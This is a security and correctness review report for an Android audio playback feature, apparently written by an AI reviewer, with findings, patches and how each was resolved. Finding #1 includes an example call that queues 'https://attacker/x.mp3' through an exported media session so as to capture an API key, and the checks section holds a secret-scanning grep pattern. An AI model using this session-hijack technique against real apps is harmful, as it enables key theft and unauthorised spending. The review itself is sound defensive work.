# playback — Review Report
2026-12-18 · Base ref `1418c05` (main) · `git diff 1418c05..HEAD` on `android-app/playback` (13 commits, 587fc2f..7fb1aa6: 36 files, +2092/-85; app code is the new `playback/` package (6 files), `Db.kt`, `Repository.kt`, `Api.kt`, `Settings.kt`, `ReadoutApp.kt`, `MainActivity.kt`, `ReadoutViewModel.kt`, `HomeScreen.kt`, `LibraryScreen.kt`, the manifest and Gradle, plus 4 test files), and the working tree (kanban.json and progress.md notes only).

## Verdict: BLOCKED

Two P0s are open and both need a maintainer decision. (1) Any app on the phone can make the player send the ElevenLabs key to a URL of its choosing. (2) The automatic re-create after a 404 regenerates expired chunks under Play all without the consent sheet. Neither is a Media3 edge case: the first follows from Media3's defaults, which the bytecode confirms, and the second already happened in the TASK-022 device run. Both fixes are small.

These parts check out: the credit rules work together (I traced generate, hit, re-post cached or expired, and generate again against `Db.kt`/`Repository.kt` and TASK-027's table, and also a joiner's `X-Readout-Credits: 0` and a 404 between steps), threading is sound (every player call is on the main thread, `FirstAudio` is synchronized, resume writes go through one lane), the `MediaController` is released in `onCleared` and the service scope is cancelled in `onDestroy`, HTTP statuses are never retried, and single-chunk play asks for no consent. The maintainer's decisions (media id `doc:index`, resume saved in the service, FIX-016/018 rules, the banner, listen-through, TTFA) are implemented as described. The only auto-fix is readability.

## Resolution
All seven findings are resolved (2026-12-18); the maintainer accepted every recommendation, each fix with its own FIX item and commit:
- #1 (P0): FIX-020 in f21e82e. The key goes only to the Readout server's scheme, host and port (tested against another port and another host name), and controllers from other apps get the default commands without setting or changing media items. Checked on the Pixel: the notification and media keys still work, and a miss still carries the key.
- #2 (P0): FIX-021 in fd3874b. After a 404 re-post the service carries on only if what it is about to play is free (`costAfterRepost`); otherwise it stops with "Expired on the server. Play again to generate it (~N credits)." This applies to single chunks too, not only Play all as suggested, because the single row had also shown "0 cr". PRD story 42 and the 404 edge case were amended. Checked on the Pixel: Play all and a single chunk both re-posted without generating, then the next Play all showed the sheet.
- #3 (P2): FIX-022 in fa59b78 (no message for a cancelled call, with an interrupted-load test).
- #4 (P2): not changed in code; documented as a known limitation here and in the Android README (TASK-026). A possible later fix (the server tells the paying install about the charge on its next chunk request) is recorded as a future feature idea in `.claude/features/charge-reconciliation/idea.md`.
- #5 (P3): FIX-023 in e2bd5c1 (any stop of the re-create cancels the clock; checked with a failing re-post on the Pixel).
- #6 (P3): FIX-024 in 5bc75df (not-found shows only when the re-create gives up; checked with an always-404 stub).
- #7 (P3): the reviewer's formatting, committed as FIX-019 in 87a47f6.

With both P0s fixed, the cycle is no longer blocked. Final checks: 48 JVM tests, lint (no `ExportedService` warning: the manifest says why the service is exported) and spotless pass, every mutation spec touched in the fixes kills all its mutations, and CI passed on PR 7.

## Findings
| # | Severity | Category | Location (file:line) | Finding | Fix status |
|---|----------|----------|----------------------|---------|------------|
| 1 | P0 | A2 keys / A3 consent | `playback/PlaybackService.kt:136`, `playback/ChunkSource.kt:52`, `AndroidManifest.xml:34` | The exported `MediaSessionService` accepts every controller with all commands, and the default `onAddMediaItems` accepts any item that has a URI. The player's OkHttp client adds `X-ElevenLabs-Key` to every host. Any installed app, with no permission, can `setMediaItems("https://attacker/x.mp3")` and receive the key. It can also queue uncached chunk URLs and spend credits. | fixed as FIX-020 in f21e82e (key only to the server's origin; other apps' controllers can't set the queue) |
| 2 | P0 | A3 consent | `playback/PlaybackService.kt:76-96` (`Queue.all` at :91) | After a 404 under Play all, the re-post marks the expired chunks `NOT_FETCHED` and the service replays `Queue.all` straight away. That regenerates every expired chunk from the resume point on without the sheet, on a card that said "~0 cr to play". | fixed as FIX-021 in fd3874b (for Play all and single chunks: carry on only when free, else stop with the cost) |
| 3 | P2 | C correctness | `playback/ChunkSource.kt:71-72` | A load that the player cancels before its headers arrive (another chunk tapped, a seek, a skip, or deleting the playing document) is reported as "Can't reach the Readout server." It flashes until the next response. After a delete it stays. | fixed as FIX-022 in fa59b78 |
| 4 | P2 | C money honesty | `playback/ChunkSource.kt:64-94`, `backend/app/chunks.py:211-218` | A miss cancelled before its headers is still generated and charged: the server's generation is a detached task. The app never sees `X-Readout-Credits`, so the chunk stays "not fetched", its next play is a hit, and it shows "cache · 0 cr". "spent" under-counts. | won't fix in code (maintainer decision, 2026-12-18): documented as a known limitation, in this report and in the Android README (TASK-026) |
| 5 | P3 | C measurement | `playback/PlaybackService.kt:83-92` | When the re-create fails (an error, a deleted document, or a chunk no longer in the manifest), the TTFA clock keeps running. A later Play from the notification or mini player (which doesn't call `tapped()`) then logs and saves the time since the old tap, possibly minutes, as "fresh N ms" on Home. | fixed as FIX-023 in e2bd5c1 |
| 6 | P3 | C / UX | `playback/ChunkSource.kt:86-91` | During an automatic re-create the banner shows "The server no longer has this; it needs to be created again." until the next chunk loads. If the 404 came from preloading the next chunk, it shows for the rest of the current chunk. | fixed as FIX-024 in 5bc75df |
| 7 | P3 | E readability | `playback/ChunkSource.kt:100-106`, `PlaybackService.kt:46-51`, `PlayerConnection.kt:102-110` | ktlint had wrapped three expressions into hard-to-scan shapes: `super\n.getRetryDelayMsFor(\ninfo,\n)`, `.setUsage(\nC.USAGE_MEDIA,\n)`, and two five-line `?.` chains in `sync`. | fixed by the reviewer; committed as FIX-019 in 87a47f6 |

### 1 (P0): another app can get the key, or spend credits, through the media session
**Evidence.** `PlaybackService` builds `MediaSession.Builder(this, player)` with no callback, and the service is `exported="true"`. Lint flags it as `ExportedService`. I checked the Media3 1.11.1 bytecode:
- `MediaSession.Callback.onConnect` defaults to `AcceptedResultBuilder` with `DEFAULT_PLAYER_COMMANDS`, which is every command.
- The default `onAddMediaItems` accepts any item whose `localConfiguration` is non-null. `onSetMediaItems` delegates to it.
- `MediaControllerImplBase` sends items with `toBundleIncludeLocalConfiguration`, and the session's `MediaItem.fromBundle` restores the URI.
- The player's `DefaultMediaSourceFactory(OkHttpDataSource.Factory(client))` then opens that URI, and `keyInterceptor` adds the key whatever the host.

So a third-party `MediaController` can send the stored key to its own server. It can also queue `<BASE_URL>/v1/chunks/<uncached>.mp3`, which generates on the user's key. This breaks hard rule 2 and the copy "Sent with each request so the server can call ElevenLabs for you", and it is a second path around hard rule 3.

**Suggested patch** (two small parts, defence in depth):
```kotlin
// PlaybackService.onCreate
session =
    MediaSession
        .Builder(this, player)
        .setSessionActivity(openApp)
        .setCallback(
            object : MediaSession.Callback {
                // Only this app's screens choose what plays. Another app could otherwise queue any URL:
                // the player would send it the ElevenLabs key, or generate chunks on it.
                override fun onAddMediaItems(
                    session: MediaSession,
                    controller: MediaSession.ControllerInfo,
                    mediaItems: MutableList<MediaItem>,
                ): ListenableFuture<MutableList<MediaItem>> =
                    if (controller.packageName == packageName) {
                        Futures.immediateFuture(mediaItems)
                    } else {
                        Futures.immediateFailedFuture(UnsupportedOperationException())
                    }
            },
        ).build()
```
In addition, the chunk client should send the key only to the Readout server. One way is `keyInterceptor(key, host = BASE_URL.toHttpUrl().host)`, which skips the header when `request.url.host != host`. That also protects against a redirect. A `ChunkSourceTest` case covers it: open a URL on a second MockWebServer and assert that no `X-ElevenLabs-Key` arrives. The notification, headphone buttons and Bluetooth only send play, pause, seek and next, so they keep working. Check them again on a device.

### 2 (P0): the 404 re-create spends credits without the sheet under Play all
**Evidence.** The backend returns 404 only when the audio is gone and the spec is gone too (`backend/app/chunks.py:165-170` checks `audio_size` first). So after a 404, the re-created chunk is always a miss, and so is every other chunk whose server copy expired with it. `Repository.repost` takes each chunk's status from the new manifest, `NOT_FETCHED` for these, which is the FIX-003 rule. `recreate` then calls `Queue.all(doc, …)` and plays it. Nothing checks `consentForPlayAll()`. The TASK-022 run shows this: "Chunk 1 of 'Device run one' expired … GET 404, POST 200, GET 200 … spent went from 1,540 to 2,337 (+797)". That card had been fully fetched, so Play all showed no sheet. In the worst case, a document over 90 days old regenerates in full (up to 10,000 credits) after a tap the user was told was free. This contradicts the maintainer's decision "Play all asks consent when chunks are not fetched", and story 36 ("never spend credits without seeing the cost"). Story 42 ("re-create it automatically and keep playing") pulls the other way, so the maintainer has to settle it.

**Suggested patch.** Keep the automatic re-create for a single chunk: tapping its row is consent for that chunk. Under Play all, continue only if the re-created document costs nothing. Otherwise stop and let the card's Play all show the sheet with the new cost:
```kotlin
val queue =
    if (single) {
        doc.chunks.find { it.index == chunk.index }?.let { Queue.one(doc, it, BuildConfig.BASE_URL) }
    } else if (doc.consentForPlayAll() == null) {
        Queue.all(doc, BuildConfig.BASE_URL)
    } else {
        // The server forgot audio this device had: generating it again costs credits, so Play all asks first.
        container.chunks.report("This document's audio expired on the server. Tap Play all to see what it costs.")
        null
    } ?: return@launch // (with finding 5: cancel the TTFA clock here too)
```
One case changes: a document older than 90 days that was never played, where the user had just accepted the sheet, now asks a second time (with the same or a higher cost). That is rare, and the second ask shows the true number. If accepted, update story 42 / the PRD's 404 edge case and the TASK-020 note in the same commit.

### 3 (P2): a cancelled load reads as "Can't reach the Readout server"
**Evidence.** I ran a scratch Robolectric test, since deleted: open a chunk through `ChunkSource.dataSourceFactory()` against a MockWebServer that holds its headers back for 3 s, then interrupt the loading thread. Media3's `Loader.LoadTask.cancel` does exactly this (`executorThread.interrupt()`, Loader.java:424-427). The result was `HttpDataSourceException: InterruptedIOException`, and `chunks.error.value == "Can't reach the Readout server."`. A miss holds its headers until ElevenLabs' first byte (`_listen` waits for `anext(reader)`), so switching chunks during that wait shows the banner. Deleting the playing document while it loads leaves the banner up, because nothing clears it.

**Suggested patch:**
```kotlin
.addInterceptor { chain ->
    record(chain.request().header(KEY_HEADER) != null, chain.call()::isCanceled) { chain.proceed(chain.request()) }
}
...
} catch (e: IOException) {
    // A load the player gave up on (another chunk, a seek, a stop) is not a failure to show.
    if (!canceled()) _error.value = ApiError.Unreachable.message
    throw e
}
```
Test: the scratch test above, asserting `assertNull(chunks.error.value)`.

### 4 (P2): a cancelled miss is charged but not recorded
`ChunkService._start` runs the generation as its own `asyncio` task, which `_tasks` keeps alive, so a client disconnect doesn't stop it and the key is charged. The charge only reaches the app in the response headers, and a load cancelled before the headers (finding 3's window: tap another chunk, or skip in the notification, within about a second of a miss) never sees them. The chunk stays `NOT_FETCHED` (the Library still estimates it), and its next play is a hit: `CACHED`, "cache · 0 cr", not added to "spent". The client can't attribute the charge without the headers, so there is no small client fix. Two options: (a) accept it and say so where "spent" is explained, for example "spent counts what this device saw charged", or (b) have the backend report the charge on the next request for that hash from the same key fingerprint. Option (b) is more machinery than v1 needs. I'd recommend (a).

### 5 (P3): a failed re-create leaves the TTFA clock running
`onPlayerError` deliberately keeps the clock for a 404 that is being re-created. But the three early `return@launch` in `recreate` (the re-post threw, the document was deleted, or the chunk is missing from the new manifest) never call `container.firstAudio.cancel()`. Suggested: give `recreate` a single exit, `if (queue == null) { container.firstAudio.cancel(); return@launch }`, with the catch branch yielding `null` after `report(...)`.

### 6 (P3): the 404 message shows while the app fixes the 404
The service owns 404 handling, so `ChunkSource` could skip its message for a 404 (`if (response.code == 404) return response` before setting `_error`). The service would then report `ApiError.NotFound.message` itself in the branch where it gives up (`reposted == chunk`). The patch is optional. Today's wording is true, just early.

## Auto-fixes applied (committed as FIX-019 in 87a47f6)
- `android/app/src/main/java/dev/ehsanfahad/readout/playback/ChunkSource.kt`: `NoHttpRetry.getRetryDelayMsFor` is now a two-line block body (`if (… InvalidResponseCodeException) return C.TIME_UNSET` / `return super.getRetryDelayMsFor(info)`). Behaviour is unchanged. The TASK-028 spec still anchors at line 102 and kills all 12 mutations.
- `android/app/src/main/java/dev/ehsanfahad/readout/playback/PlaybackService.kt`: the audio attributes builder is a plain chain, one call per line.
- `android/app/src/main/java/dev/ehsanfahad/readout/playback/PlayerConnection.kt`: `sync` reads `metadata` once and builds `NowPlaying` on one line.
- All three edits are formatting only. A quick device look (a chunk plays with its title and "Chunk n of m" in the mini player and notification) is enough.

## Left for the maintainer
- **#1**: the session callback plus the host check on the key, with one test (patch above).
- **#2**: decide between consent and "keep playing" for the Play-all re-create (patch above). Then update the PRD's 404 edge case and story 42.
- **#3**: the `isCanceled` check and its test.
- **#4**: (a) document it, or (b) a backend change. Recommend (a).
- **#5, #6**: small service tidy-ups. #5 can ride along with #2's patch.
- Considered, not findings: (a) Resume writes go through `saves` with the re-post. The lane is free again once a write suspends into Room, so the ordering really comes from Room's serial transaction executor, which both the `UPDATE` and the `@Transaction` read use. It holds in practice. (b) A chunk hash repeated within one document (200-800 character chunks repeated verbatim) would add a miss's charge to both rows. This predates the cycle, and FIX-018 doesn't change it. (c) Switching documents loses at most 5 s of the old document's resume point, because the transition saves the new item. This matches the PRD's pause/transition/5 s rule.

## Checks run
- `cd android && JAVA_HOME=$(/usr/libexec/java_home -v 17) ./gradlew testDebugUnitTest lintDebug spotlessCheck`, run after the fixes: BUILD SUCCESSFUL. 43 tests, 0 failures. Lint has 0 errors and 12 warnings: version notices, `OldTargetApi`, `MissingApplicationIcon` (polish cycle), `SwitchIntDef` (the `when(reason)` in Measurements), and `ExportedService` (see #1).
- `python3 -I .claude/scripts/mutate-android.py .claude/features/android-app/mutations/TASK-028.json`, after the reformat: 12/12 killed, files restored byte for byte.
- Scratch Robolectric test for #3 (cancelled load leads to the Unreachable message): reproduced, then deleted. The working tree has no leftover file.
- Media3 1.11.1 bytecode (`javap`, Gradle cache) for #1: `MediaSession$Callback.onConnect`/`onAddMediaItems`/`onSetMediaItems` defaults, `MediaControllerImplBase` using `toBundleIncludeLocalConfiguration`, `MediaItem.fromBundle` restoring `localConfiguration`. Loader.java source for #3. Default retry policy (`DefaultLoadErrorHandlingPolicy`) for the no-retry decision: it does retry HTTP errors, so `NoHttpRetry` is needed.
- Backend read for #2 and #4: `backend/app/chunks.py` (`serve` ordering, detached `_generate` task, joiner credits 0) and `backend/README.md` contract.
- `git grep -nE 'sk_[A-Za-z0-9]{20,}|xi-api-key' -- android`: only the KeyVaultTest fixture. `git grep -n 'Log\.' -- android/app/src/main`: the three Measurements lines, which log a media id, a variant and a time, never a key. No `.env` or secret files in the diff. `backend/.env` not read, no network calls made.
